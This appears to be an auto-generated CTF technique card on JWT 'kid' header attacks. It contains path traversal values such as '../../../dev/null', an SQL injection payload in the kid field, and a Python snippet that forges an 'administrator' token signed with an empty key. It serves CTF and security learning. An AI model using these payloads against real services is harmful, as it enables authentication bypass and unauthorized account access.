# CTF Web - JWT & JWE Token Attacks - KID Path Traversal (Crypto-Cat)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-74F95187E873F7FE`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-jwt.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#kid-path-traversal-crypto-cat
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** CTF Skills
**Difficulty:** 

## Description

KID (Key ID) header used in file path construction for key lookup. Point to predictable file: ../../../dev/null → empty key ../../../proc/sys/kernel/hostname → predictable key content SQL injection in KID: ' UNION SELECT 'known-secret' -- (if KID queries a database)

## Concept

Apply the documented KID Path Traversal (Crypto-Cat) technique when a challenge shows the same pattern.

## Objective

Apply the documented KID Path Traversal (Crypto-Cat) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- KID (Key ID) header used in file path construction for key lookup. Point to predictable file: ../../../dev/null → empty key ../../../proc/sys/kernel/hostname → predictable key cont
- KID Path Traversal (Crypto-Cat)

## Tools

python, file

## Phases

### analysis: Recognize KID Path Traversal (Crypto-Cat)

KID (Key ID) header used in file path construction for key lookup. Point to predictable file: ../../../dev/null → empty key ../../../proc/sys/kernel/hostname → predictable key content SQL injection in KID: ' UNION SELECT 'known-secret' -- (if KID queries a database)

### exploitation: KID Path Traversal (Crypto-Cat)

Apply the documented kid path traversal (crypto-cat) technique with challenge-specific parameters and inspect the result.

```python
# /dev/null returns empty bytes -> HMAC key is empty string
forged = jwt.encode(
    {"sub": "administrator"},
    '',  # Empty string as secret
    algorithm='HS256',
    headers={"kid": "../../../dev/null"}
)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-jwt.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#kid-path-traversal-crypto-cat

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
